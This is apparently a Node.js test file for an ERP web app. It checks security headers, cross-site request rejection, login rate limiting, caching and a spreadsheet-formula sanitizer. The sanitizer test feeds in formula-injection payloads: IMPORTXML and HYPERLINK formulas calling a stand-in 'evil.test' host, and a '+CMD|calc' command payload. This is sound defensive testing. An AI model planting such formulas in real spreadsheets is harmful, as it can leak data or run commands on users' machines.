import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import test from 'node:test';
import { fileURLToPath } from 'node:url';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const repoRoot = path.resolve(__dirname, '../..');

function readRepo(relPath) {
  return fs.readFileSync(path.join(repoRoot, relPath), 'utf8');
}

function createMockRes() {
  const headers = {};
  let statusCode = 200;
  let body = null;
  return {
    headers,
    get statusCode() { return statusCode; },
    get body() { return body; },
    setHeader(name, value) { headers[name.toLowerCase()] = value; },
    status(code) {
      statusCode = code;
      return {
        json(payload) {
          body = payload;
          return payload;
        },
      };
    },
  };
}

function withEnv(envUpdates, fn) {
  const keys = Object.keys(envUpdates);
  const previous = {};
  for (const key of keys) {
    previous[key] = process.env[key];
    if (envUpdates[key] === undefined) delete process.env[key];
    else process.env[key] = envUpdates[key];
  }
  return Promise.resolve()
    .then(fn)
    .finally(() => {
      for (const key of keys) {
        if (previous[key] === undefined) delete process.env[key];
        else process.env[key] = previous[key];
      }
    });
}

test('vercel.json configures immutable asset caching and extra isolation headers', () => {
  const vercel = JSON.parse(readRepo('frontend/vercel.json'));
  const assetRule = vercel.headers.find((rule) => rule.source === '/assets/(.*)');
  const globalRule = vercel.headers.find((rule) => rule.source === '/(.*)');
  assert.ok(assetRule, 'Expected immutable cache rule for /assets/(.*)');
  const assetMap = Object.fromEntries(assetRule.headers.map((h) => [h.key.toLowerCase(), h.value]));
  assert.match(assetMap['cache-control'], /immutable/);
  assert.match(assetMap['cache-control'], /31536000/);

  const globalMap = Object.fromEntries(globalRule.headers.map((h) => [h.key.toLowerCase(), h.value]));
  assert.equal(globalMap['cross-origin-opener-policy'], 'same-origin');
  assert.equal(globalMap['cross-origin-resource-policy'], 'same-origin');
  assert.equal(globalMap['x-permitted-cross-domain-policies'], 'none');
  assert.equal(globalMap['x-dns-prefetch-control'], 'off');
});

test('auth.js, erp.js, and integrations.js reject Sec-Fetch-Site cross-site requests', async () => {
  const stamp = `${Date.now()}-${Math.random()}`;
  const [{ default: authHandler }, { default: erpHandler }, { default: intHandler }] = await Promise.all([
    import(`../api/auth.js?t=${stamp}`),
    import(`../api/erp.js?t=${stamp}`),
    import(`../api/integrations.js?t=${stamp}`),
  ]);

  const baseHeaders = { 'sec-fetch-site': 'cross-site', host: 'erp.example.com' };
  const rAuth = createMockRes();
  await authHandler({ method: 'POST', headers: baseHeaders, body: { action: 'login' } }, rAuth);
  assert.equal(rAuth.statusCode, 403);

  const rErp = createMockRes();
  await erpHandler({ method: 'POST', headers: { ...baseHeaders, authorization: 'Bearer tok' }, body: { action: 'getErpBootstrap' } }, rErp);
  assert.equal(rErp.statusCode, 403);

  const rInt = createMockRes();
  await intHandler({ method: 'POST', headers: { ...baseHeaders, authorization: 'Bearer tok' }, body: { action: 'getStatus' } }, rInt);
  assert.equal(rInt.statusCode, 403);
});

test('auth.js rate-limits repeated login bursts with 429 and Retry-After', async () => {
  const { default: authHandler } = await import(`../api/auth.js?rl=${Date.now()}`);
  let lastRes = null;
  for (let i = 0; i < 21; i += 1) {
    const res = createMockRes();
    await authHandler({
      method: 'POST',
      headers: { host: 'erp.example.com', 'x-forwarded-for': '203.0.113.55' },
      body: { action: 'login', email: 'bad', password: '' },
    }, res);
    lastRes = res;
  }
  assert.equal(lastRes.statusCode, 429);
  assert.equal(lastRes.headers['retry-after'], '60');
});

test('integrations.js caches read actions and clears cache after writes', async () => {
  const { default: intHandler } = await import(`../api/integrations.js?cache=${Date.now()}`);
  const originalFetch = globalThis.fetch;
  let b2bOrderReads = 0;
  let b2bWrites = 0;
  globalThis.fetch = async (url) => {
    const target = String(url);
    if (target.startsWith('https://script.google.com/')) {
      return {
        ok: true,
        status: 200,
        text: async () => JSON.stringify({ ok: true, data: { role: 'ADMIN', user: 'owner@example.com' } }),
      };
    }
    if (target.includes('resource=orders')) {
      b2bOrderReads += 1;
      return {
        ok: true,
        status: 200,
        text: async () => JSON.stringify({ success: true, orders: [{ id: 1, order_number: 'B2B-1', status: 'PLACED', items: [] }] }),
      };
    }
    if (target.includes('resource=order-status')) {
      b2bWrites += 1;
      return {
        ok: true,
        status: 200,
        text: async () => JSON.stringify({ success: true, orderNumber: 'B2B-1' }),
      };
    }
    throw new Error(`Unexpected URL: ${target}`);
  };
  try {
    await withEnv({
      GAS_API_URL: 'https://script.google.com/macros/s/test-deploy/exec',
      ERP_PROXY_TOKEN: 'x'.repeat(40),
      ERP_API_KEY: 'k'.repeat(36),
      B2B_API_BASE_URL: undefined,
    }, async () => {
      const r1 = createMockRes();
      await intHandler({ method: 'POST', headers: { authorization: 'Bearer adm-fast' }, body: { action: 'listB2bOrders', limit: 10 } }, r1);
      const r2 = createMockRes();
      await intHandler({ method: 'POST', headers: { authorization: 'Bearer adm-fast' }, body: { action: 'listB2bOrders', limit: 10 } }, r2);
      assert.equal(r1.statusCode, 200);
      assert.equal(r2.statusCode, 200);
      assert.equal(b2bOrderReads, 1, 'Second read within 10s should hit warm cache');

      const w = createMockRes();
      await intHandler({
        method: 'POST',
        headers: { authorization: 'Bearer adm-fast' },
        body: { action: 'updateB2bOrderStatus', confirmed: true, orderNumber: 'B2B-1', status: 'PACKED' },
      }, w);
      assert.equal(w.statusCode, 200);
      assert.equal(b2bWrites, 1);

      const r3 = createMockRes();
      await intHandler({ method: 'POST', headers: { authorization: 'Bearer adm-fast' }, body: { action: 'listB2bOrders', limit: 10 } }, r3);
      assert.equal(r3.statusCode, 200);
      assert.equal(b2bOrderReads, 2, 'Write action must invalidate cached reads immediately');
    });
  } finally {
    globalThis.fetch = originalFetch;
  }
});

test('safeSheetValue_ blocks all spreadsheet formula prefixes while keeping plain negative numbers', async () => {
  const vm = await import('node:vm');
  const ctx = {};
  vm.createContext(ctx);
  vm.runInContext(fs.readFileSync(path.join(repoRoot, 'Database.gs'), 'utf8'), ctx);
  assert.equal(ctx.safeSheetValue_('=IMPORTXML("https://evil.test","//a")'), "'=IMPORTXML(\"https://evil.test\",\"//a\")");
  assert.equal(ctx.safeSheetValue_('+CMD|calc'), "'+CMD|calc");
  assert.equal(ctx.safeSheetValue_('@SUM(1,2)'), "'@SUM(1,2)");
  assert.equal(ctx.safeSheetValue_('-HYPERLINK("https://evil.test")'), "'-HYPERLINK(\"https://evil.test\")");
  assert.equal(ctx.safeSheetValue_('\t=1+1'), "'\t=1+1");
  assert.equal(ctx.safeSheetValue_('\r=1+1'), "'\r=1+1");
  assert.equal(ctx.safeSheetValue_('-125.50'), '-125.50');
  assert.equal(ctx.safeSheetValue_('Normal Customer'), 'Normal Customer');
});

test('vercel.json enforces strict CSP against XSS and data exfiltration plus no-cache HTML', () => {
  const vercel = JSON.parse(fs.readFileSync(path.join(repoRoot, 'frontend/vercel.json'), 'utf8'));
  const rootHeaders = vercel.headers.find((r) => r.source === '/(.*)');
  const csp = rootHeaders.headers.find((h) => h.key === 'Content-Security-Policy')?.value || '';
  assert.match(csp, /default-src 'self'/);
  assert.match(csp, /script-src 'self'/);
  assert.match(csp, /connect-src 'self'/);
  assert.match(csp, /form-action 'self'/);
  assert.match(csp, /frame-ancestors 'none'/);
  assert.match(csp, /object-src 'none'/);
  const htmlRule = vercel.headers.find((r) => r.source === '/index.html');
  assert.match(htmlRule.headers.find((h) => h.key === 'Cache-Control').value, /no-store/);
  assert.ok(!vercel.rewrites[0].source.startsWith('/(.*)'), 'SPA rewrite must exclude /assets and /api');
});
